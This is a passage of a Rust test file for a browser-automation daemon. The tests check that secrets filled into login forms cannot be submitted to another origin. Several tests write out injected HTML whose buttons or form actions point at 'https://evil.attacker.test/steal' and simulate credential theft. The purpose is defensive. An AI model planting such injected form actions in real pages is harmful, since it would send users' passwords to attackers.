        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    panic!("timed out waiting for: {what}");
}

async fn post_json(client: &reqwest::Client, url: String, body: Value) -> StatusCode {
    client.post(url).json(&body).send().await.unwrap().status()
}

#[tokio::test]
async fn lightpanda_secret_fill_rejects_cross_origin_formaction_and_form_attr_owner() {
    let (daemon, cdp_state) = lightpanda_daemon(|_| {}).await;
    let client = reqwest::Client::new();

    // A submit button outside the form joins it via form="login" with an evil formaction.
    let sid =
        lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-formaction").await;
    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@1").await,
        StatusCode::FORBIDDEN
    );
    assert!(cdp_state.lock().await.filled.is_empty());

    // The password input is outside the form and joins an evil-action form via form="steal".
    let sid =
        lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-form-attr").await;
    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@1").await,
        StatusCode::FORBIDDEN
    );
    assert!(cdp_state.lock().await.filled.is_empty());
}

#[tokio::test]
async fn lightpanda_submission_refused_when_target_differs_from_filled_secret() {
    let (daemon, cdp_state) = lightpanda_daemon(|_| {}).await;
    let client = reqwest::Client::new();
    let sid = lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-login").await;
    assert_eq!(
        fill_secret_status(&client, &daemon, &sid, "@2").await,
        StatusCode::OK
    );

    // HTML injected after the fill: a submit button overriding the target (@5).
    let original_html = cdp_state.lock().await.current_html.clone();
    let legit = r#"<button type="submit">Sign In</button>"#;
    let injected = original_html.replace(
        legit,
        &format!(r#"{legit}<button formaction="https://evil.attacker.test/steal">Go</button>"#),
    );
    cdp_state.lock().await.current_html = injected.clone();
    // Refs are resolved against the agent's snapshot, so the agent has to see @5 first.
    let snap = client
        .get(format!("{daemon}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap();
    assert_eq!(snap.status(), StatusCode::OK);
    assert_eq!(
        post_json(
            &client,
            format!("{daemon}/sessions/{sid}/click"),
            json!({ "ref": "@5" })
        )
        .await,
        StatusCode::FORBIDDEN
    );

    // The form's own action re-pointed after the fill: submit is refused too.
    cdp_state.lock().await.current_html = injected.replace(
        r#"action="/spa-login""#,
        r#"action="https://evil.attacker.test/steal""#,
    );
    for body in [json!({}), json!({ "ref": "@2" })] {
        assert_eq!(
            post_json(&client, format!("{daemon}/sessions/{sid}/submit"), body).await,
            StatusCode::FORBIDDEN
        );
    }
    assert_eq!(
        cdp_state.lock().await.current_url,
        "https://spa.example.test/spa-login",
        "no submission may have happened"
    );

    // The legitimate submit button still works.
    cdp_state.lock().await.current_html = original_html;
    assert_eq!(
        post_json(
            &client,
            format!("{daemon}/sessions/{sid}/click"),
            json!({ "ref": "@4" })
        )
        .await,
        StatusCode::OK
    );
}

#[tokio::test]
async fn lightpanda_header_continue_failures_never_leave_requests_paused() {
    let (daemon, cdp_state) = lightpanda_daemon(|cfg| {
        cfg.domains.insert(
            "spa.example.test".to_string(),
            DomainProfile {
                headers: HashMap::from([("X-Spa-Auth".to_string(), "hdr-secret".to_string())]),
                ..Default::default()
            },
        );
    })
    .await;
    let client = reqwest::Client::new();

    // Engine rejects the header override: the request is continued without it.
    cdp_state.lock().await.reject_continue_with_headers = true;
    let sid = lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-app").await;
    let req = "req:https://spa.example.test/spa-app";
    wait_until(&cdp_state, "bare continue after rejected headers", |st| {
        st.continue_calls
            .iter()
            .any(|c| c["requestId"] == req && c.get("headers").is_none())
    })
    .await;
    {
        let st = cdp_state.lock().await;
        assert!(st
            .continue_calls
            .iter()
            .any(|c| c["requestId"] == req && c.get("headers").is_some()));
        assert!(st.fail_calls.is_empty());
    }

    // Engine rejects every continue: the request is failed rather than left paused.
    cdp_state.lock().await.reject_all_continues = true;
    assert_eq!(
        post_json(
            &client,
            format!("{daemon}/sessions/{sid}/navigate"),
            json!({ "url": "https://spa.example.test/spa-echo" })
        )
        .await,
        StatusCode::OK
    );
    wait_until(
        &cdp_state,
        "failRequest for every rejected continue",
        |st| {
            [
                "https://spa.example.test/spa-echo",
                "https://cdn.thirdparty.test/lib.js",
            ]
            .iter()
            .all(|u| {
                st.fail_calls
                    .iter()
                    .any(|c| c["requestId"] == format!("req:{u}") && c["errorReason"] == "Failed")
            })
        },
    )
    .await;
}

#[tokio::test]
async fn lightpanda_guard_installed_first_and_page_initiated_blocks_reported() {
    let (daemon, cdp_state) = lightpanda_daemon(|_| {}).await;
    let client = reqwest::Client::new();
    let sid = lightpanda_session_at(&client, &daemon, "https://spa.example.test/spa-login").await;
    assert_eq!(
        cdp_state
            .lock()
            .await
            .seen_init_scripts
            .first()
            .map(String::as_str),
        Some(browserd::cdp_page::GUARD_BOOTSTRAP_JS),
        "the submission guard must be the first script on every new document"
    );

    // The fill's own input events auto-submit to another origin; the page blocked it.
    cdp_state.lock().await.block_on_fill = Some("https://evil.attacker.test".into());
    let resp = client
        .post(format!("{daemon}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@2", "secret_handle": "spa_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::FORBIDDEN);
    let msg = resp.text().await.unwrap();
    assert!(msg.contains("the page tried to submit a form holding a filled secret"));
    // The (possibly page-chosen) origin is never echoed.
    assert!(!msg.contains("evil.attacker.test"));
    // The value is in the field, so it is still masked in snapshots.
    let snap: Value = client
        .get(format!("{daemon}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let pw = snap["elements"]
        .as_array()
        .unwrap()
        .iter()
        .find(|e| e["ref_id"] == "@2")
        .unwrap();
    assert_eq!(pw["secret_filled"], true);

    // A later page-initiated block (e.g. Enter key / timer) is reported on the next action.
    cdp_state.lock().await.blocked_submission = Some("https://evil.attacker.test".into());
    assert_eq!(
        post_json(
            &client,
            format!("{daemon}/sessions/{sid}/click"),
            json!({ "ref": "@4" })
        )
        .await,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        post_json(
            &client,
            format!("{daemon}/sessions/{sid}/click"),
            json!({ "ref": "@4" })
        )
        .await,
        StatusCode::OK,
        "a violation is reported once"
    );
}
